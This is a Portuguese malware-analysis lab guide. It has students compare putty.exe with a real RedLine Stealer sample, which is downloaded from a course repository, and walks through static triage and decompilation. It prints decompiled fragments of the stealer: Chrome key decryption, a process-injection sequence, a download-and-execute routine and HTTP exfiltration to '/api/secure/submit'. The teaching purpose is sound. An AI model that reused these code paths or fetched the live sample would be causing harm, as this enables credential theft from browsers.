# Guia prático · análise guiada de um executável (putty.exe)

Roteiro para executar junto com a aula, com a tela dividida, slides de um lado, este guia e o terminal do outro.
Usamos um arquivo **legítimo** (o PuTTY, baixado do site oficial) para treinar o método sem risco. Ninguém executa nada:
toda a análise é estática, no laboratório REMnux montado na Aula 02 ([lab-remnux.md](../aula-02/lab/lab-remnux.md)).

**Tempo:** cerca de 40 minutos. **Onde:** VM REMnux. **O que entregar:** a ficha da amostra (modelo no fim).

**Lado a lado com um infostealer real.** Em cada etapa, depois de rodar o comando no `putty.exe`, rode o mesmo comando
no `redline.exe`, uma amostra real do RedLine Stealer que fica na mesma pasta (ver o fim da etapa 1). Os quadros
**Lado a lado** mostram o que muda. A amostra é um executável de Windows, e dentro do REMnux (Linux) ele é só um
arquivo inerte. Mesmo assim, não tente executá-lo e volte ao snapshot **Limpa** ao terminar.

O método tem quatro etapas, e cada uma termina num *checkpoint*, uma pergunta que decide se vale continuar:

| Etapa | Pergunta |
|---|---|
| 1. Aquisição e cadeia de custódia | O arquivo que analiso é exatamente o que coletei? |
| 2. Triagem | Existe algo suspeito o bastante para gastar mais tempo? |
| 3. Análise estática básica | O que o arquivo diz sobre si mesmo? |
| 4. Inteligência | O que o mundo já sabe sobre ele? |

---

## 0. Aquecimento com hash, tipo, strings e entropia

Antes do executável, os quatro conceitos num arquivo de texto qualquer.

```bash
cd ~/Desktop
nano teste.txt            # escreva a palavra teste, salve com Ctrl+O e saia com Ctrl+X
sha256sum teste.txt       # impressão digital forte (64 caracteres)
md5sum teste.txt          # impressão digital curta e antiga, ainda usada nas buscas
```

Abra o arquivo de novo, troque uma letra (`Teste`) e recalcule o `sha256sum`. O hash muda por completo. Hash igual
significa o mesmo arquivo, em qualquer lugar do mundo.

```bash
file teste.txt            # teste.txt: ASCII text
mv teste.txt teste        # tira a extensão
file teste                # continua ASCII text, o tipo vem do conteúdo, não do nome
strings teste             # mostra as sequências de caracteres legíveis
```

**Entropia** mede o quão aleatórios são os bytes, de 0 a 8. Texto e código ficam entre 4 e 6, e dados comprimidos ou
criptografados, perto de 8. No Detect It Easy (abra o DIE gráfico no REMnux, carregue o arquivo e clique em
**Entropy**), o arquivo `teste` dá cerca de **1,9: not packed**.

---

## 1. Aquisição e cadeia de custódia

```bash
mkdir -p ~/Desktop/lab/putty
cd ~/Desktop/lab/putty
curl -LO https://the.earth.li/~sgtatham/putty/latest/w64/putty.exe
ls
```

Calcule os hashes **assim que o arquivo chegar** e anote na ficha:

```bash
sha256sum putty.exe
md5sum putty.exe
```

Descubra o tipo real e os metadados:

```bash
file putty.exe      # PE32+ executable (GUI) x86-64, for MS Windows, 10 sections
stat putty.exe      # tamanho em bytes e as datas do arquivo no disco
exiftool putty.exe  # metadados gravados dentro do arquivo
```

| Comando | O que observar |
|---|---|
| `file` | **PE32+** = executável Windows de 64 bits (PE32 seria 32 bits). **GUI** = programa com janela. Número de seções |
| `stat` | **Modify** (conteúdo), **Change** (metadados), **Access** (último acesso), **Birth** (criação naquele disco). Se o acesso é depois da coleta, o arquivo foi aberto |
| `exiftool` | **Time Stamp** (data de compilação), **Entry Point**, versão do produto. São pistas **forjáveis** e nunca provam nada sozinhas |

> Os valores mudam a cada nova versão do PuTTY. Em 13/11/2026, a versão 0.85 tinha SHA-256
> `d01fdb5aae8f112526040a39b0bfb9e27d813003178645e65f8d1cfdb2a26c87`.

**Checkpoint 1.** Executável Windows de 64 bits com janela, que declara ser o PuTTY de Simon Tatham, hashes
registrados. Nenhum indício de malware, então siga para a triagem.

### Baixe a amostra de comparação (RedLine)

Ainda na pasta `~/Desktop/lab/putty`, baixe o zip do repositório do curso, extraia com a senha `infected` e confira o
hash:

```bash
cd ~/Desktop/lab/putty
curl -LO https://github.com/luizpsalomao/credenciais-infostealers-wb-2026/raw/main/aula-03/amostras/redline.exe_f7856dc0.zip
7z x redline.exe_f7856dc0.zip -pinfected
mv f7856dc0*.exe redline.exe
sha256sum redline.exe    # tem de dar f7856dc0d9a74e8bccfc47b55b24fe170f568b87feb7a8cb9c54fd81eee0f68d
```

Se preferir, baixe pelo navegador do REMnux em
[aula-03/amostras/redline.exe_f7856dc0.zip](https://github.com/luizpsalomao/credenciais-infostealers-wb-2026/raw/main/aula-03/amostras/redline.exe_f7856dc0.zip). Detalhes da amostra no
[LEIA-ME das amostras](amostras/LEIA-ME.md).

> **Lado a lado · etapa 1.** Rode `file`, `stat` e `exiftool` no `redline.exe`.
>
> | Comando | putty.exe | redline.exe |
> |---|---|---|
> | `file` | `PE32+ executable (GUI) x86-64, for MS Windows, 10 sections` | `PE32+ executable (GUI) x86-64 Mono/.Net assembly, for MS Windows, 2 sections`. Também é um programa de 64 bits com janela, mas feito em **.NET** |
> | `exiftool`, versão do produto | Diz ser o PuTTY, de Simon Tatham | Diz ser da **Microsoft**, "Host Process for Windows Services", `RuntimeHost.exe`. Essa é a descrição oficial do `svchost.exe`, um processo do próprio Windows (confira nas propriedades do svchost, aba Detalhes) |
> | `exiftool`, **Time Stamp** | Data plausível | **2045:04:07**, uma data no futuro, forjada |
>
> Nada disso prova sozinho que é malware, mas já há uma contradição para guardar. Um programa da Microsoft numa pasta
> qualquer, com data de compilação no futuro.

---

## 2. Triagem

### Detect It Easy

```bash
diec putty.exe                    # compilador e ferramenta de assinatura
diec --heuristicscan putty.exe    # acrescenta suspeitas por heurística
diec --entropy putty.exe          # entropia total e por seção
```

- O `--heuristicscan` pode mostrar **Packer: Generic**. É uma suspeita a confirmar, não uma conclusão.
- No `--entropy`, veja **onde** está a entropia alta. No PuTTY, está só no **.rsrc** (ícones e recursos) e no
  **overlay** (a assinatura anexada ao fim do arquivo). O código (**.text**) fica normal, em torno de 6,4.
- Na prática, seção de código acima de **7,2** e quase sem strings é sinal forte de empacotamento.

### Seções

```bash
objdump -h putty.exe
```

Se o `objdump` responder `file format not recognized` ou não listar as seções, use o `readpe`, que lê o mesmo cabeçalho.

```bash
readpe -S putty.exe | grep -E "Name:|CNT_CODE"
```

No `readpe`, cada seção aparece como uma linha `Name:`, e a de código vem seguida de `IMAGE_SCN_CNT_CODE`. Sem o
`grep`, ele mostra todos os detalhes de cada seção (tamanho, endereço e permissões). Use `| less` para rolar.

Só o `.text` deve estar marcado como **CODE**. Nomes padrão do compilador da Microsoft (`.text`, `.rdata`, `.data`,
`.pdata`, `.rsrc`, `.reloc`) não são suspeitos, mas nomes estranhos (`UPX0`, `.vmp0`, aleatórios) merecem atenção.

### Importações

```bash
pedump --imports putty.exe | less    # q para sair
```

As importações mostram quais funções do Windows o programa pode usar. No PuTTY aparecem muitas da `GDI32.dll`
(desenhar janelas e texto), coerentes com um programa gráfico. O aviso `[?] can't find file_offset` é do pedump e não
interrompe a listagem.

### Assinatura digital

Se o osslsigncode não estiver instalado, rode `sudo apt update && sudo apt install -y osslsigncode`.

```bash
# Quem assinou?
osslsigncode verify -in putty.exe 2>&1 | grep -A 5 "Signer's certificate:" | head -n 6
# A assinatura é válida?
osslsigncode verify -in putty.exe 2>&1 | grep "^Signature verification:" | sort -u
```

Anote na ficha o **Subject** (quem assinou), o **Issuer** (a autoridade certificadora) e o **Serial** do certificado.
O serial será o ponto de partida do [pivô pelo certificado](pivo-certificado.md).

Para ver o mesmo certificado por dentro do arquivo, abra o **pe-tree** (no REMnux, `pe-tree putty.exe`) e expanda
`SECURITY_DIRECTORY`.

> Assinatura válida **não** é atestado de inocência. Certificados são roubados, obtidos com fraude ou usados para
> assinar malware. Em CTI, o certificado é um artefato que liga amostras da mesma campanha.

**Checkpoint 2.** A suspeita de packer veio de uma heurística, a entropia alta está só nos ícones e na assinatura,
seções e importações são coerentes e a assinatura é válida e do autor. A hipótese mais forte é o PuTTY legítimo.

> **Lado a lado · etapa 2.** Rode `diec`, `objdump -h` (ou `readpe -S`), `pedump --imports` e `osslsigncode verify` no `redline.exe`.
>
> | Comando | putty.exe | redline.exe |
> |---|---|---|
> | `diec` | Compilador C/C++ da Microsoft | `Library: .NET Framework(v4.6.2, CLR v4.0.30319)` |
> | `diec --heuristicscan` | Pode mostrar `Packer: Generic` | `(Heur)Protection: Obfuscation`, o código foi embaralhado de propósito para dificultar a leitura |
> | `diec --entropy` | `.text` em torno de 6,4 | `.text` em **6,57**, que o DIE já marca como *packed*. Ainda abaixo de 7,2, e a etapa 3 mostra o porquê |
> | `objdump -h` ou `readpe -S` | 10 seções com nomes padrão | Só **2**, `.text` e `.rsrc`, o normal de um programa .NET |
> | `pedump --imports` | Muitas funções da `GDI32.dll` e de outras DLLs | **Nenhuma**. Programas .NET de 64 bits não importam funções do Windows diretamente, é o *runtime* .NET que faz isso |
> | `osslsigncode verify` | Assinado por Simon Tatham, assinatura válida | **`No signature found`** |
>
> Aqui a contradição da etapa 1 fica forte. O arquivo diz ser da Microsoft, mas **não tem assinatura nenhuma**. Os
> programas da Microsoft são assinados. A hipótese de arquivo legítimo cai.

---

## 3. Análise estática básica com strings

```bash
strings -a putty.exe -n 5 | grep -i http
floss putty.exe | less          # opcional, recupera também strings montadas em execução (demora mais)
```

No PuTTY aparecem o site do autor e as URLs da cadeia do certificado (Sectigo, USERTrust). Num malware, procure
URLs, IPs, domínios, caminhos de arquivo, comandos e nomes de navegadores ou carteiras.

**Checkpoint 3.** Strings compatíveis com o que o arquivo declara ser.

> **Lado a lado · etapa 3.** No `redline.exe`, o mesmo comando quase não mostra nada.
>
> ```bash
> strings -a redline.exe -n 5 | grep -i http
> ```
>
> Aparecem só nomes de classes (`HttpWebRequest`, `HttpWebResponse`) e uma linha enorme que começa com `H4sI`. Esse
> começo é a marca de um arquivo **gzip escrito em Base64**, ou seja, conteúdo compactado e escondido dentro do
> programa. É ele que sobe a entropia do `.text`.
>
> Programas .NET guardam os textos do programador em **UTF-16** (dois bytes por letra), que o `strings` normal não lê.
> Use a opção `-el`:
>
> ```bash
> strings -el redline.exe | less    # q para sair
> strings -el redline.exe | grep -iE "wallet|login data|cookies|tdata|leveldb|filezilla|vpn|steam|ip\.sb"
> ```
>
> Agora o arquivo se revela. Aparecem o caminho dos dados do Chrome (`%USERPROFILE%\AppData\Local\Google\Chrome\User
> Data`, `Login Data`, `Cookies`), cerca de 20 extensões de carteira de criptomoeda (`...|YoroiWallet`, `...|RoninWallet`,
> `...|Coin98Wallet`), `wallet.dat`, a sessão do Telegram (`Telegram Desktop\tdata`), o Discord
> (`discord\Local Storage\leveldb`), o FileZilla (`sitemanager.xml`), VPNs (NordVPN, ProtonVPN, OpenVPN), o Steam e
> `https://api.ip.sb/ip`, um serviço que devolve o IP público da vítima. Nada disso combina com um "Host Process for
> Windows Services". É a lista de compras de um infostealer.
>
> Aparecem também textos soltos que o `strings` não explica, como `127.0.0.1:1912`, `net.tcp://` e caminhos
> `C:\Users\artem\...`. O bônus logo abaixo mostra o que são.

---

## Bônus · análise estática avançada do RedLine (opcional)

Até aqui, toda a análise foi **estática básica**, ou seja, olhar o arquivo por fora (tipo, metadados, assinatura,
textos) sem executá-lo. Este bônus dá um passo na **estática avançada**, que é ler o código do programa. O objetivo
continua sendo o da aula, achar **capacidades** e **indicadores** (IOCs), e não entender cada linha do malware.

### Por que dá para ler o código do RedLine e não o do PuTTY

| | putty.exe | redline.exe |
|---|---|---|
| Linguagem | C | C#, na plataforma .NET |
| O que o compilador gera | Código de máquina, instruções do processador. Os nomes de funções e variáveis se perdem | **IL** (linguagem intermediária) mais **metadados**, que guardam os nomes das classes, dos métodos e os textos |
| Como ler | Desmontando em assembly, com Ghidra ou IDA. Trabalhoso e fora do escopo do curso | Com um **descompilador** (*decompiler*), que devolve um código C# quase igual ao original |

Duas pistas da triagem dizem que o caminho está aberto. O `file` e o `diec` mostraram que o arquivo é **.NET**, e a
entropia do `.text` (6,57) mostrou que o código **não está cifrado**. A ofuscação detectada pelo DIE só trocou nomes
(`Entity1`, `Id2`...), sem esconder a lógica. Se o código estivesse cifrado (entropia perto de 8), seria preciso
desempacotar antes, e isso fica para a sandbox.

A ferramenta é o **`ilspycmd`**, a versão de terminal do ILSpy, que já vem no REMnux. Ela só **lê** o arquivo, como o
`strings`. Nada é executado.

### Passo 1 · Descompile

```bash
cd ~/Desktop/lab/putty
ilspycmd putty.exe 2>&1 | head -1          # no PuTTY ele recusa
ilspycmd -p -o redline_src redline.exe     # no RedLine ele gera o código
```

No PuTTY, a resposta é `PE file does not contain any managed metadata`, ou seja, o arquivo não tem metadados .NET e
o ILSpy não serve para ele. No RedLine, `-p` pede um projeto completo e `-o redline_src` escolhe a pasta onde ele é
salvo. Veja o que foi gerado.

```bash
find redline_src -type f | sed 's/.*\.//' | sort | uniq -c
```

```text
     96 cs
      1 csproj
      1 ico
      1 txt
```

São **96 arquivos `.cs`**, um por classe, o `.csproj` (a descrição do projeto), o ícone e **um `.txt`**, um arquivo que
estava embutido dentro do executável. Guarde esse `.txt`.

### Achado 1 · o que ele sabe fazer

Cada classe virou um arquivo com o nome dela, e os nomes que a ofuscação não trocou funcionam como um sumário.

```bash
ls redline_src | grep -iE "wallet|discord|vpn|telegram|chrome|update|systeminfo|sender"
```

Aparecem `AllWallets`, `Discord`, `OpenVPN`, `TelegramSessionParser` e `SystemInfoHelper` (roubo e coleta de dados da
máquina), `ChromeAppBoundDecryptor` (um módulo só para o Chrome), `DownloadUpdate` e `DownloadAndExecuteUpdate`
(baixar e abrir arquivos) e `FullInfoSender`, `PartsSender` e `SecureWebSender` (envio do que foi roubado).

**O que isso acrescenta.** O `strings -a` também mostra esses nomes, mas soltos entre cerca de 2 mil linhas e sem
dizer o que fazem. Uma sandbox mostra só o que a amostra fez nos minutos em que rodou, na máquina dela. Se não havia
Telegram ou carteira instalados, esses módulos não aparecem no relatório. O código mostra tudo o que o malware sabe
fazer.

### Achado 2 · a configuração

```bash
grep -nE "IP = |ID = |Key = " redline_src/Arguments.cs
grep -n "net.tcp" redline_src/ConnectionProvider.cs | cut -c1-120
```

```text
20:		IP = "127.0.0.1:1912";
21:		ID = "test";
23:		Key = "";
```

A classe `Arguments` é a **configuração** que o criminoso preenche ao gerar o executável. **IP** é o servidor que
recebe os dados roubados (o C2), **ID** identifica a campanha e **Key** é a chave que cifra o IP. O `127.0.0.1:1912`
que o `strings -el` mostrava solto ganha nome e função.

Nesta amostra, o IP é **127.0.0.1**, a própria máquina, e o ID é **test**. É um **build de teste**, que entregaria os
dados ao próprio computador. O Triage chega à mesma configuração (C2 `127.0.0.1:1912`, botnet `test`), porque tem um
extrator para a família RedLine, e o código confirma e explica. Por isso uma sandbox não mostraria nenhum C2 externo, e
não há infraestrutura para bloquear. A chave vazia explica por que o IP está em texto puro (em builds reais ele vem cifrado). Os caminhos
`C:\Users\artem\...` vistos no `strings` são logs de depuração do programa, outro sinal de teste. O nome de usuário de
quem compilou é uma pista, não uma atribuição. A segunda linha mostra que o envio usa **net.tcp**, o canal típico do
RedLine.

### Achado 3 · a DLL escondida

O `.txt` embutido é o `H4sI` que o `strings` mostrou na etapa 3. **`H4sI` é o prefixo clássico de um arquivo gzip**
(um arquivo compactado, como um zip) escrito em Base64. Todo gzip começa com os bytes `1f 8b 08`, e em Base64 eles
viram sempre `H4sI`. Viu `H4sI`, pense em arquivo compactado escondido. Dá para tirá-lo de dentro.

```bash
head -c 40 redline_src/dll_b64.txt; echo                           # começa com H4sI
base64 -d redline_src/dll_b64.txt | gunzip > dll_escondida.bin     # desfaz o Base64 e descompacta o gzip
file dll_escondida.bin
sha256sum dll_escondida.bin
```

```text
dll_escondida.bin: PE32+ executable (DLL) (GUI) x86-64, for MS Windows, 6 sections
9ac0f1863b43f2329c040bd084029a9ca63b7e6ef3aca16186b1b30627b8c0fe  dll_escondida.bin
```

Dentro do RedLine há uma **DLL de Windows** de 64 bits. Na consulta de 10/12/2026, o hash dela **não estava no
MalwareBazaar nem no VirusTotal**. Só o UnpacMe, um serviço que desempacota amostras e extrai o que vem embutido,
chegou ao mesmo hash (aparece na página do RedLine no MalwareBazaar). Nenhum comando anterior mostraria esse IOC,
porque a DLL só existe compactada. Anote o hash na ficha. A DLL é tão inerte no REMnux quanto o `redline.exe`.

### Achado 3 · a chave dos cookies, o motivo da DLL

```bash
grep -nE "\"encrypted_key|\"app_bound_encrypted_key|ProtectedData.Unprotect|AesGcm256.Decrypt" \
  redline_src/ChromeAppBoundDecryptor.cs | cut -c1-120
```

```text
206:  int num2 = text3.IndexOf("\"encrypted_key\":\"");
221:  byte[] array4 = ProtectedData.Unprotect(array3, (byte[])null, (DataProtectionScope)0);
233:  int num4 = text3.IndexOf("\"app_bound_encrypted_key\":\"");
550:  return AesGcm256.Decrypt(encryptedBytes, masterKey, iv);
```

O Chrome não guarda cookies e senhas em texto puro. Cada valor é cifrado com **AES-256**, e a **chave mestra** tem 256
bits, ou seja, **32 bytes**. Ela fica no arquivo `Local State` do perfil do navegador.

| Época | Campo no Local State | Quem consegue abrir a chave |
|---|---|---|
| Até 2024 | `encrypted_key` | Qualquer programa rodando como o usuário, pela DPAPI do Windows (linha 221). Era só pedir |
| Desde julho de 2024 (Chrome 127) | `app_bound_encrypted_key` | Só o próprio Chrome (*App-Bound Encryption*) |

O RedLine lê os dois formatos. Para o novo, ele precisa rodar código **de dentro do navegador**, e é para isso que
leva a DLL escondida. Com a chave de 32 bytes em mãos, a função da linha 550 decifra cada cookie e senha.

### Achado 3 · como a DLL entra no Chrome

A técnica se chama **injeção de processo** (*process injection*, MITRE ATT&CK T1055), colocar código para rodar dentro
de outro processo. Ela volta na parte de infecção e captura. Aqui a variante é o *manual mapping*, em que o RedLine
monta a DLL na memória do navegador por conta própria, sem gravá-la no disco.

```bash
grep -nE \
  "ExtractViaManualMap\(text|= GetNativeDll\(\)|CreateProcess\(browser|WriteProcessMemory\(lp|CreateRemoteThread\(lp|ReadProcessMemory\(lp" \
  redline_src/ChromeAppBoundDecryptor.cs | cut -c1-120
```

| Linha | O que faz |
|---|---|
| 253 `ExtractViaManualMap(text4, array6)` | Chama a rotina com o caminho do navegador e a chave cifrada |
| 322 `GetNativeDll()` | Pega a DLL escondida, decodificada do `dll_b64.txt` |
| 329 `CreateProcess(..., 4u, ...)` | Abre o navegador **suspenso**, parado e sem janela (`4u` é `CREATE_SUSPENDED`) |
| 351 `WriteProcessMemory(..., array, ...)` | Escreve a **chave cifrada** na memória do navegador |
| 474 e 476 | Carregam no navegador duas bibliotecas do Windows de que a DLL precisa |
| 507 `WriteProcessMemory(..., array2, ...)` | Escreve a **DLL** na memória do navegador |
| 510 `CreateRemoteThread(...)` | Põe a DLL para **rodar dentro do Chrome**, recebendo a chave |
| 516 `ReadProcessMemory(...)` | Lê de volta a **chave decifrada**, os 32 bytes. Depois o navegador é encerrado |

É também a resposta para o `pedump` vazio da etapa 2, porque as funções do Windows que o RedLine usa estão declaradas
aqui, no código. Para a Aula 04, guarde que um processo que abre o navegador suspenso e escreve na memória dele é
comportamento de alto sinal para um EDR.

### Achado 4 · baixa e executa outro programa

```bash
grep -nE "DownloadFile|Process.Start" redline_src/DownloadAndExecuteUpdate.cs
```

```text
18:			new WebClient().DownloadFile(array[0], Environment.ExpandEnvironmentVariables(array[1]));
19:			System.Diagnostics.Process.Start(new ProcessStartInfo
```

`DownloadFile` baixa um arquivo de um endereço enviado pelo operador, e `Process.Start` o executa. O stealer vira
**porta de entrada** para outro malware, e esse acesso pode ser revendido. Numa sandbox isso dificilmente aparece,
porque depende de o servidor do criminoso mandar a tarefa durante a análise.

### Achado 5 · onde ficam os dados roubados

Muitos stealers montam o log numa pasta temporária (`Passwords.txt`, `Information.txt`, um zip) antes de enviar. Este
não.

```bash
grep -rnE \
  "new MemoryStream\(\)\)|EncryptEnvelope\(raw|api/secure/submit|GetTempFileName|File.Delete\(tempFileName" \
  redline_src --include=*.cs | cut -c1-120
```

```text
redline_src/Program2.cs:47:  using (MemoryStream memoryStream = new MemoryStream())
redline_src/SecureWebSender.cs:21:  byte[] array2 = RedlineClientSecurity.EncryptEnvelope(rawPayload);
redline_src/SecureWebSender.cs:22:  string requestUriString = "http://" + text + ":" + num + "/api/secure/submit";
redline_src/MemoryCollect.cs:87:  string tempFileName = Path.GetTempFileName();
redline_src/MemoryCollect.cs:123:  File.Delete(tempFileName);
```

1. Tudo o que é roubado vira um pacote **na memória** (`MemoryStream`).
2. O pacote é **cifrado** com a chave pública do servidor do criminoso (`EncryptEnvelope`).
3. E sai por **HTTP POST** para `http://<C2>:<porta>/api/secure/submit`. Se falhar, ele tenta o canal `net.tcp`.
4. A única escrita em disco é uma **cópia temporária** do banco de cookies do Firefox (o navegador trava o original),
   apagada logo em seguida.

Para quem investiga, sobra **pouco no disco**. A evidência está na **rede** (o caminho `/api/secure/submit` é um IOC) e
na **memória** do processo, se for capturada a tempo.

### O que só o código mostrou

| O quê | strings | sandbox | código (ilspycmd) |
|---|---|---|---|
| Capacidades | nomes soltos entre cerca de 2 mil linhas | só o que rodou, na máquina dela | cada módulo, com o seu código |
| Configuração | `127.0.0.1:1912` sem contexto | o Triage extrai IP e botnet, porque conhece a família | confirma e explica, build de teste e chave vazia |
| DLL escondida | só o começo, `H4sI...` | o ANY.RUN nem viu ameaça. Só o UnpacMe, que extrai, achou a DLL | a DLL extraída e o hash |
| Injeção no Chrome | nomes de funções, sem ordem | só se houver Chrome na máquina | a sequência e o motivo |
| Baixar e executar | o nome da classe | só com ordem do operador | `DownloadFile` e `Process.Start` |
| Onde ficam os dados | nada | o tráfego, se o servidor existir | memória, cifrados, POST `/api/secure/submit` |

Ler o código não substitui a sandbox nem a inteligência, **completa** as duas. Vale a pena quando o arquivo é **.NET** e
**não está cifrado**. Fora disso, fique na sandbox e na inteligência.

Ao terminar, apague a pasta `redline_src` e o `dll_escondida.bin`, ou volte ao snapshot **Limpa**.

---

## 4. Inteligência

Pesquise o **SHA-256** (nunca envie o arquivo antes de pesquisar):

| Serviço | Onde | O que olhar |
|---|---|---|
| VirusTotal | https://www.virustotal.com, busca pelo hash | Aba **Detection** (quantos detectam), **Details** (assinatura, datas), **Behavior** (sandboxes) |
| Triage | https://tria.ge, aba **Reports**, busca `sha256:<hash>` | Nota de 0 a 10, família, comportamento, configuração extraída |
| Filescan | https://www.filescan.io, aba **Threat Hunting** | Veredito e indicadores |

Ou tudo de uma vez pelo terminal, com o script do guia [amostras-e-sandboxes.md](amostras-e-sandboxes.md):

```bash
python3 sandbox_api.py consultar <sha256>
```

**Conclusão esperada.** Binário legítimo, sem suspeitas. O valor do exercício está no método, e cada etapa responde a
uma pergunta, e só se avança quando a anterior não resolve.

> **Lado a lado · etapa 4.** Pesquise o SHA-256 do `redline.exe`
> (`f7856dc0d9a74e8bccfc47b55b24fe170f568b87feb7a8cb9c54fd81eee0f68d`). Resultado das consultas de 10/12/2026:
>
> | Fonte | O que diz | O que ensina |
> |---|---|---|
> | VirusTotal | **54 de 68** antivírus detectam, rótulo `trojan.msil/yogi`, nome original `RuntimeHost.exe` | Primeira submissão em 15/09/2026, um mês antes do MalwareBazaar |
> | MalwareBazaar | **RedLineStealer**, visto em 19/10/2026, enviado da Hungria | A família vem de quem envia, e as regras YARA confirmam |
> | Triage | Nota **10**, família **redline**, configuração extraída com C2 `127.0.0.1:1912` e botnet `test` | A sandbox extraiu a mesma configuração que o código mostra no bônus |
> | ANY.RUN (relatório ligado no MalwareBazaar) | **No threats detected** | Sandbox também erra. Um build de teste pode não fazer nada visível |
> | Filescan | **malicious**, 10 de 16 motores do MetaDefender Cloud | Mais uma fonte independente |
> | UnpacMe (ligado no MalwareBazaar) | Regras de RedLine, de MetaStealer e de gzip em Base64 embutido, e a DLL `9ac0f186...` extraída | O desempacotador achou o mesmo `H4sI` do strings |
>
> A inteligência confirma o que as etapas 1 a 3 mostraram. Os números mudam com o tempo, anote a data da consulta.
>
> Ao terminar, apague o `redline.exe` e o zip, ou volte ao snapshot **Limpa**.

---

## Modelo de ficha da amostra

```text
Arquivo:            putty.exe
Origem / data:      https://the.earth.li/~sgtatham/putty/latest/w64/putty.exe  ·  dd/mm/aaaa hh:mm
SHA-256:
MD5:
Tipo (file):
Tamanho (stat):
Compilação (exiftool):
Assinatura:         Subject / Issuer / Serial / válida?
Entropia:           total / seções acima de 7,2
Imports relevantes:
Strings relevantes:
Inteligência:       VirusTotal x/y · Triage nota · família
Conclusão (com grau de confiança):
```
